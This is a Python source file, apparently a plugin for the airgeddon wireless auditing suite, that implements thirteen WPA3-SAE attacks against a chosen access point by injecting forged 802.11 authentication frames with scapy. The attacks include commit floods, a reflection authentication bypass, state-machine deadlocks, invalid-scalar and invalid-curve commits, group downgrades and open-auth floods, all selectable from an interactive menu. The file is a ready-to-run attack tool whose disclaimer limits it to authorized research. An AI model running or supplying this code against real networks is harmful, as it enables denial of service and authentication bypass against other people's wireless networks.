#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
WPA3-SAE Formal Attacks - airgeddon plugin engine
================================================================================
Derived from the WPA3-SAE Formal Attack Suite v2 by Nuseo (MIT License,
Copyright (c) 2026 Nuseo): https://github.com/Nuseo1/WPA3-SAE-Formal-Attack-Suite
which is based on: "What a Mesh: Formal Security Analysis of WPA3 SAE"
(arXiv:2603.23352v1, Metere et al., 2026)
Errata: IEEE 802.11-24/0027r0-r2 & 0744r1 (Accepted Patches)
Dragonblood research: https://wpa3.mathyvanhoef.com/

Adapted for airgeddon by skinnypuppy: single interface, single target,
interactive attack menu, SIGTERM-safe for airgeddon window management.

FOR AUTHORIZED RESEARCH & ISOLATED TEST ENVIRONMENTS ONLY.
Usage against unauthorized networks violates computer crime laws.
================================================================================
ATTACKS IMPLEMENTED (Paper Sections & Errata):
1. commit_flood                     : §VI-B (Cookie Guzzler / Anti-Clogging Bypass)
2. reflection_attack                : §VI-A, Erratum #23 (Replay/Auth Bypass via cL=cR)
3. memory_exhaustion                : §VI-B (Known-MAC Resource Drain)
4. deadlock                         : §VI-B, Erratum #16, #17 (COMMITTED → Invalid Commit → No Del)
5. zero_scalar                      : §12.4.5.4 (Invalid Scalar=0)
6. invalid_curve                    : §12.4.5.4 (Identity Element=0)
7. downgrade                        : §12.4.8.6.4, Erratum #19 (Weak MODP Groups + MAC Logic)
8. open_auth                        : Legacy 802.11 DoS (algo=0)
9. unknown_pw_id                    : §VI-C, Erratum #1, #16 (Stall in NOTHING State)
10. simultaneous_pw_id_conflict     : §VI-C-1 (Non-termination Loop via PW-ID conflict)
11. group_mismatch_tiebreaker_deadlock : §VI-C-3, Erratum #M (MAC Tiebreaker Deadlock)
12. threshold_boundary              : §12.4.6, App.B.C (Boundary > vs >= check)
13. silent_discard                  : §12.4.8.6.3, App.B.K (Sniffing invalid commit responses)
================================================================================
"""
import os
import random
import signal
import socket
import subprocess
import sys
import time
from threading import Lock, Thread

try:
    from scapy.all import RadioTap, Dot11, Dot11Auth, conf, sniff
except ImportError:
    print("scapy is required: pip install scapy (or distro package python3-scapy)")
    sys.exit(1)

# ------------------------------------------------------------------------------
# CONFIG
# ------------------------------------------------------------------------------
BURST_SIZE = 128
ANTI_CLOGGING_THRESHOLD = 5
INTER_PACKET_GAP = 0.0001
PACKETS_PER_SECOND_LIMIT = 1000000
LOG_DELAY_BETWEEN_BURSTS = 0.05
LOG_EVERY_N_BURSTS = 7

SHUTDOWN_FLAG = False

SAE_GROUP_BYTES = {
    19: b'\x13\x00', 20: b'\x14\x00', 21: b'\x15\x00',
    22: b'\x16\x00', 23: b'\x17\x00', 24: b'\x18\x00'
}
SAE_GROUP_LENGTHS = {
    19: (32, 64), 20: (48, 96), 21: (66, 132),
    22: (32, 256), 23: (32, 384), 24: (32, 512)
}

ATTACKS = [
    ("commit_flood", "Cookie Guzzler / Omnivore (DoS)"),
    ("reflection_attack", "SAE-Reflection (Auth-Bypass test, Erratum #23)"),
    ("memory_exhaustion", "Known-MAC Resource Drain (DoS)"),
    ("deadlock", "State Machine Deadlock (Errata #16, #17)"),
    ("zero_scalar", "Invalid Scalar=0 (Dragonblood)"),
    ("invalid_curve", "Identity Element=0 (Dragonblood)"),
    ("downgrade", "Group Downgrade (Erratum #19)"),
    ("open_auth", "Legacy Open Authentication Flood (DoS)"),
    ("unknown_pw_id", "Password Identifier Stall (Errata #1, #16)"),
    ("simultaneous_pw_id_conflict", "Password Identifier Conflict (Non-termination)"),
    ("group_mismatch_tiebreaker_deadlock", "MAC Tiebreaker Deadlock (Erratum #M)"),
    ("threshold_boundary", "Anti-Clogging Boundary Test (Erratum #C)"),
    ("silent_discard", "Silent Discard Validation (Erratum #K)"),
]

STRINGS = {
    "banner": {
        "ENGLISH": "WPA3-SAE Formal Attacks (derived from Nuseo's Formal Attack Suite, MIT) - paper: arXiv:2603.23352v1",
        "SPANISH": "Ataques formales WPA3-SAE (derivado de Formal Attack Suite de Nuseo, MIT) - paper: arXiv:2603.23352v1",
    },
    "menu": {
        "ENGLISH": "Select an attack to run against the target (Ctrl-C on an attack returns here):",
        "SPANISH": "Selecciona un ataque contra el objetivo (Ctrl-C dentro de un ataque vuelve aquí):",
    },
    "chosen": {
        "ENGLISH": "Running attack",
        "SPANISH": "Ejecutando ataque",
    },
    "target": {
        "ENGLISH": "Target",
        "SPANISH": "Objetivo",
    },
    "exit": {
        "ENGLISH": "Exiting.",
        "SPANISH": "Saliendo.",
    },
}


def tr(key):
    lang = sys.argv[4] if len(sys.argv) > 4 else "ENGLISH"
    return STRINGS.get(key, {}).get(lang, STRINGS.get(key, {}).get("ENGLISH", key))


def log(msg):
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


def handle_sigterm(_sig, _frame):
    global SHUTDOWN_FLAG
    SHUTDOWN_FLAG = True


signal.signal(signal.SIGTERM, handle_sigterm)
signal.signal(signal.SIGINT, handle_sigterm)

# ------------------------------------------------------------------------------
# HELPERS (MACs, payloads, channels, sockets) - from the original suite
# ------------------------------------------------------------------------------


def get_unicast_rand_mac() -> str:
    """Generates a valid Locally Administered Unicast MAC address (Bit 0 = 0, Bit 1 = 1)."""
    b = [random.randint(0x00, 0xff) for _ in range(6)]
    b[0] = (b[0] & 0xfe) | 0x02
    return ":".join(f"{x:02x}" for x in b)


def get_greater_mac(target_bssid: str) -> str:
    """Generates a Unicast MAC address numerically strictly greater than the target BSSID."""
    try:
        bssid_val = int(target_bssid.replace(':', ''), 16)
    except ValueError:
        return get_unicast_rand_mac()

    max_unicast = 0xfeffffffffff
    if bssid_val >= max_unicast:
        return "fe:ff:ff:ff:ff:ff"

    for _ in range(1000):
        candidate = get_unicast_rand_mac()
        if int(candidate.replace(':', ''), 16) > bssid_val:
            return candidate
    return "fe:ff:ff:ff:ff:ff"


def build_sae_payload(group_id: int, scalar: bytes, element: bytes, pw_id: str = None) -> bytes:
    """
    Builds SAE Commit payload per IEEE 802.11-2020 §12.4.5.4 & §9.4.2.248.
    Includes proper Element ID Extension (ID=255, ExtID=33) header for Password Identifier.
    """
    group_bytes = SAE_GROUP_BYTES.get(group_id, group_id.to_bytes(2, 'little'))
    payload = group_bytes + scalar + element
    if pw_id is not None:
        pw_bytes = pw_id.encode('utf-8')
        payload += bytes([255, len(pw_bytes) + 1, 33]) + pw_bytes
    return payload


def detect_band(channel: int) -> str:
    """Infers the band from an airgeddon channel number."""
    if channel <= 14:
        return "2.4GHz"
    if channel <= 177:
        return "5GHz"
    return "6GHz"


def channel_to_freq(channel: int, band: str) -> int:
    """Converts channel number and band (2.4GHz, 5GHz, 6GHz) into MHz frequency."""
    if band == "2.4GHz":
        return 2484 if channel == 14 else 2407 + (channel * 5)
    if band == "5GHz":
        return 5000 + (channel * 5)
    if band == "6GHz":
        return 5935 if channel == 2 else 5950 + (channel * 5)
    raise ValueError(f"Unsupported band: {band}")


def set_channel(interface: str, channel: int, band: str) -> bool:
    """Frequency-based channel switching with phy fallback for legacy drivers."""
    subprocess.run(['ip', 'link', 'set', interface, 'up'], capture_output=True)
    time.sleep(0.1)
    try:
        freq = channel_to_freq(channel, band)
        res = subprocess.run(['iw', 'dev', interface, 'set', 'freq', str(freq)],
                             capture_output=True, text=True, timeout=2)
        if res.returncode == 0:
            time.sleep(0.2)
            return True
        info = subprocess.run(['iw', 'dev', interface, 'info'], capture_output=True, text=True, timeout=2)
        phy_num = next((line.strip().split()[1] for line in info.stdout.splitlines()
                        if line.strip().startswith('wiphy')), None)
        if phy_num is not None:
            res_ch = subprocess.run(['iw', 'phy', f'phy{phy_num}', 'set', 'channel', str(channel)],
                                    capture_output=True, timeout=2)
            if res_ch.returncode == 0:
                time.sleep(0.2)
                return True
    except Exception as e:
        log(f"[CHANNEL] Setup failed on {interface} ({band}, Ch {channel}): {e}")
    return False


def open_l2_socket(interface: str, dry_run: bool = False):
    """Opens a persistent Scapy L2socket to avoid per-burst kernel RCU synchronization stalls."""
    if dry_run:
        return None
    try:
        sock = conf.L2socket(iface=interface)
        try:
            sock.outs.settimeout(0.05)
        except Exception:
            pass
        return sock
    except Exception as e:
        log(f"[SOCKET] Could not open L2socket on {interface}: {e}")
        return None


def close_l2_socket(sock):
    if sock is not None:
        try:
            sock.close()
        except Exception:
            pass


def safe_send(pkt, sock, interface: str, dry_run: bool = False):
    """Sends a single packet over the persistent L2socket, re-opening on failure if needed."""
    if dry_run:
        return sock
    if sock is None:
        sock = open_l2_socket(interface, dry_run)
    if sock is not None:
        try:
            sock.send(pkt)
        except Exception:
            close_l2_socket(sock)
            sock = open_l2_socket(interface, dry_run)
    return sock


def send_burst(packet_list: list, sock, interface: str, dry_run: bool = False):
    """
    Paper-aligned burst sending using a persistent L2socket with timeout
    to prevent CSMA/CA freezes and kernel synchronize_net() bottlenecks.
    """
    if not packet_list or dry_run:
        return sock
    if sock is None:
        sock = open_l2_socket(interface, dry_run)
        if sock is None:
            time.sleep(1)
            return None

    start = time.time()
    for p in packet_list:
        try:
            sock.send(p)
        except (socket.timeout, BlockingIOError, TimeoutError):
            time.sleep(0.002)
        except OSError as e:
            if e.errno == 105:  # ENOBUFS
                time.sleep(0.005)
            elif e.errno in (19, 6, 100):  # ENODEV / ENXIO / ENETDOWN
                log(f"[HW ERROR] {interface} lost or down ({e}). Recreating socket...")
                close_l2_socket(sock)
                time.sleep(1.0)
                sock = open_l2_socket(interface, dry_run)
                break
            else:
                log(f"[SEND] {interface}: {e}")
                break
        except Exception as e:
            log(f"[SEND] {interface}: {e}")
            break
        if INTER_PACKET_GAP > 0:
            time.sleep(INTER_PACKET_GAP)

    elapsed = time.time() - start
    target = len(packet_list) / PACKETS_PER_SECOND_LIMIT
    if elapsed < target:
        time.sleep(target - elapsed)
    return sock


def _silent_discard_callback(bssid: str, results: dict, lock_obj):
    """Sniffer callback to categorize AP responses to invalid commits."""
    bssid_lower = bssid.lower()

    def cb(pkt):
        if pkt.haslayer(Dot11Auth) and pkt.addr2 and pkt.addr2.lower() == bssid_lower:
            status = pkt[Dot11Auth].status
            with lock_obj:
                if status == 0:
                    results['accepted'] += 1
                elif status in (15, 17):
                    results['rejected'] += 1
                else:
                    results['other'] += 1
    return cb


def random_scalar_element(group_id: int):
    """Random-format scalar/element of correct length for a group (fallback without captured pairs)."""
    s_len, e_len = SAE_GROUP_LENGTHS[group_id]
    return os.urandom(s_len), os.urandom(e_len)


# ------------------------------------------------------------------------------
# ATTACK ENGINE (§VI-A, §VI-B, §VI-C) - from the original suite
# ------------------------------------------------------------------------------
def run_attacker_process(interface, bssid, initial_channel, band, attack_type, dry_run=False):
    """Main attacker loop. Runs until SIGTERM/SIGINT from airgeddon window management or Ctrl-C."""
    log(f"[ATTACK] {interface} | Band: {band} | Channel: {initial_channel} | Attack: {attack_type}")
    if not set_channel(interface, initial_channel, band):
        log(f"[ATTACK] {interface}: Channel setup warning on {band} Ch {initial_channel}, continuing...")

    group_ids = [19, 20] if band != "2.4GHz" else [19]
    group_index = 0
    sock = open_l2_socket(interface, dry_run)
    burst_count = 0
    own_commit_cache = set()
    bssid_lower = bssid.lower()

    def make_commit(mac: str, seq: int = 1, gid: int = 19, s_bytes: bytes = None, f_bytes: bytes = None, pw_id: str = None):
        if s_bytes is None or f_bytes is None:
            gen_s, gen_f = random_scalar_element(gid)
            if s_bytes is None:
                s_bytes = gen_s
            if f_bytes is None:
                f_bytes = gen_f
        payload = build_sae_payload(gid, s_bytes, f_bytes, pw_id)
        return (
            RadioTap() /
            Dot11(type=0, subtype=11, addr1=bssid, addr2=mac, addr3=bssid) /
            Dot11Auth(algo=3, seqnum=seq, status=0) /
            payload
        )

    try:
        while not SHUTDOWN_FLAG:
            active_group = group_ids[group_index % len(group_ids)]
            group_index += 1

            packets = []
            t0 = time.time()

            if attack_type == "commit_flood":
                # Unique Unicast MACs across the burst to force new AP state allocations
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(get_unicast_rand_mac(), gid=active_group))

            elif attack_type == "reflection_attack":
                own_mac = get_unicast_rand_mac()
                s, f = random_scalar_element(active_group)
                own_commit_cache.add(own_mac.lower())
                sock = safe_send(make_commit(own_mac, gid=active_group, s_bytes=s, f_bytes=f), sock, interface, dry_run)

                def reflection_cb(pkt):
                    nonlocal sock
                    if (
                        pkt.haslayer(Dot11Auth) and
                        pkt.addr2 and pkt.addr2.lower() == bssid_lower and
                        pkt.addr1 and pkt.addr1.lower() in own_commit_cache and
                        pkt[Dot11Auth].algo == 3 and pkt[Dot11Auth].seqnum == 1
                    ):
                        # Replay the AP's own SAE Commit payload (cR) back as our Commit (cL = cR)
                        ap_payload = bytes(pkt[Dot11Auth].payload)
                        reflect_pkt = (
                            RadioTap() /
                            Dot11(type=0, subtype=11, addr1=bssid, addr2=pkt.addr1, addr3=bssid) /
                            Dot11Auth(algo=3, seqnum=1, status=0) /
                            ap_payload
                        )
                        sock = safe_send(reflect_pkt, sock, interface, dry_run)
                        own_commit_cache.discard(pkt.addr1.lower())
                        log(f"[REFLECTION] Reflected AP commit back from {pkt.addr1} (cL=cR)")

                if not dry_run:
                    sniff(iface=interface, prn=reflection_cb, timeout=2, store=False)
                own_commit_cache.clear()
                time.sleep(0.5)

            elif attack_type == "memory_exhaustion":
                # Without captured known-MACs, fall back to fresh random unicast MACs
                macs = [get_unicast_rand_mac() for _ in range(ANTI_CLOGGING_THRESHOLD)]
                for m in macs:
                    packets.append(make_commit(m, gid=active_group))
                packets *= (BURST_SIZE // max(1, len(macs)))

            elif attack_type == "deadlock":
                mac = get_unicast_rand_mac()
                packets.append(make_commit(mac, gid=active_group))
                s_len, e_len = SAE_GROUP_LENGTHS[active_group]
                inv_s = b'\x01' + b'\x00' * (s_len - 1)
                inv_f = b'\x01' + b'\x00' * (e_len - 1)
                for _ in range(BURST_SIZE - 1):
                    packets.append(make_commit(mac, gid=active_group, s_bytes=inv_s, f_bytes=inv_f))

            elif attack_type == "zero_scalar":
                s_len = SAE_GROUP_LENGTHS[active_group][0]
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(get_unicast_rand_mac(), gid=active_group, s_bytes=b'\x00' * s_len))

            elif attack_type == "invalid_curve":
                e_len = SAE_GROUP_LENGTHS[active_group][1]
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(get_unicast_rand_mac(), gid=active_group, f_bytes=b'\x00' * e_len))

            elif attack_type == "downgrade":
                for g in [22, 23]:
                    s_len, e_len = SAE_GROUP_LENGTHS[g]
                    for _ in range(BURST_SIZE // 2):
                        packets.append(
                            make_commit(get_unicast_rand_mac(), gid=g, s_bytes=os.urandom(s_len), f_bytes=os.urandom(e_len))
                        )

            elif attack_type == "open_auth":
                for _ in range(BURST_SIZE):
                    packets.append(
                        RadioTap() /
                        Dot11(type=0, subtype=11, addr1=bssid, addr2=get_unicast_rand_mac(), addr3=bssid) /
                        Dot11Auth(algo=0, seqnum=1, status=0)
                    )

            elif attack_type == "unknown_pw_id":
                macs = [get_unicast_rand_mac() for _ in range(ANTI_CLOGGING_THRESHOLD)]
                for m in macs:
                    s, f = random_scalar_element(active_group)
                    unk_id = f"malicious_{random.randint(1000, 9999)}"
                    packets.append(make_commit(m, gid=active_group, s_bytes=s, f_bytes=f, pw_id=unk_id))
                packets *= max(1, BURST_SIZE // max(1, len(macs)))

            elif attack_type == "simultaneous_pw_id_conflict":
                mac = get_unicast_rand_mac()
                pw_id_a = f"profile_{random.randint(1, 9)}"
                pw_id_b = f"profile_{random.randint(10, 19)}"
                for _ in range(BURST_SIZE // 2):
                    s, f = random_scalar_element(active_group)
                    packets.append(make_commit(mac, gid=active_group, s_bytes=s, f_bytes=f, pw_id=pw_id_a))
                    packets.append(make_commit(mac, gid=active_group, s_bytes=s, f_bytes=f, pw_id=pw_id_b))

            elif attack_type == "group_mismatch_tiebreaker_deadlock":
                attacker_mac = get_greater_mac(bssid)
                mismatch_group = 20 if active_group == 19 else 19
                s_len, e_len = SAE_GROUP_LENGTHS[mismatch_group]
                inv_s, inv_f = b'\x00' * s_len, b'\x00' * e_len
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(attacker_mac, gid=mismatch_group, s_bytes=inv_s, f_bytes=inv_f))

            elif attack_type == "threshold_boundary":
                macs = [get_unicast_rand_mac() for _ in range(ANTI_CLOGGING_THRESHOLD)]
                for m in macs:
                    packets.append(make_commit(m, gid=active_group))

            elif attack_type == "silent_discard":
                res = {'accepted': 0, 'rejected': 0, 'other': 0}
                lock_obj = Lock()
                sniff_thread = None
                if not dry_run:
                    sniff_thread = Thread(target=sniff, kwargs={
                        'iface': interface,
                        'prn': _silent_discard_callback(bssid, res, lock_obj),
                        'timeout': 3,
                        'store': False,
                        'lfilter': lambda p: p.haslayer(Dot11Auth) and p.addr2 and p.addr2.lower() == bssid_lower
                    })
                    sniff_thread.start()
                    time.sleep(0.05)

                s_len = SAE_GROUP_LENGTHS[active_group][0]
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(get_unicast_rand_mac(), gid=active_group, s_bytes=b'\x00' * s_len))

                sock = send_burst(packets, sock, interface, dry_run)
                packets = []
                if sniff_thread is not None:
                    sniff_thread.join()

                log(
                    f"[SILENT_DISCARD] AP Response Summary: "
                    f"Accepted={res['accepted']} | Rejected={res['rejected']} | Other={res['other']}"
                )
                if res['accepted'] > 0:
                    log("[SILENT_DISCARD] CRITICAL: AP accepted invalid scalar=0!")

            else:
                log(f"[ATTACK] Unknown type: {attack_type}. Fallback to commit_flood.")
                for _ in range(BURST_SIZE):
                    packets.append(make_commit(get_unicast_rand_mac(), gid=active_group))

            if packets:
                sock = send_burst(packets, sock, interface, dry_run)
                burst_count += 1
                dt = time.time() - t0

                if burst_count % LOG_EVERY_N_BURSTS == 0:
                    log(
                        f"[BURST] Interface: {interface} | Channel: {initial_channel} | "
                        f"Attack: {attack_type.upper()} | Active Group: {active_group} | "
                        f"Burst: #{burst_count} | Duration: {dt:.3f}s"
                    )

                rate_delay = 1.0 / (PACKETS_PER_SECOND_LIMIT / BURST_SIZE)
                time.sleep(max(LOG_DELAY_BETWEEN_BURSTS, rate_delay))

    except KeyboardInterrupt:
        log(f"[STOP] Interface: {interface} interrupted")
    except Exception as e:
        log(f"[CRASH] Interface: {interface} | Error: {e}")
    finally:
        close_l2_socket(sock)
        log(f"[STOP] {interface} worker exited cleanly")


# ------------------------------------------------------------------------------
# INTERACTIVE MENU
# ------------------------------------------------------------------------------
def main():
    if len(sys.argv) < 4:
        print(f"Usage: {sys.argv[0]} <bssid> <channel> <interface> [language]")
        sys.exit(1)

    bssid = sys.argv[1]
    channel = int(sys.argv[2])
    interface = sys.argv[3]
    dry_run = os.environ.get("WFA_DRY_RUN", "0") == "1"
    band = detect_band(channel)

    print("=" * 80)
    print(tr("banner"))
    print("=" * 80)
    print(f"{tr('target')}: {bssid} | {interface} | {band} Ch {channel}"
          f"{' | DRY-RUN (no packets sent)' if dry_run else ''}")
    print()

    while not SHUTDOWN_FLAG:
        print(tr("menu"))
        for idx, (key, desc) in enumerate(ATTACKS, start=1):
            print(f"  {idx:>2}. {key} - {desc}")
        print("   0. Exit")
        try:
            choice = input("> ").strip()
        except (EOFError, KeyboardInterrupt):
            break
        if choice == "0" or choice == "":
            break
        if not choice.isdigit() or not 1 <= int(choice) <= len(ATTACKS):
            continue

        attack_key, attack_desc = ATTACKS[int(choice) - 1]
        print()
        log(f"{tr('chosen')}: {attack_key} ({attack_desc}) - press Ctrl-C to return to the menu")
        run_attacker_process(interface, bssid, channel, band, attack_key, dry_run)
        print()

    print(tr("exit"))


if __name__ == "__main__":
    main()
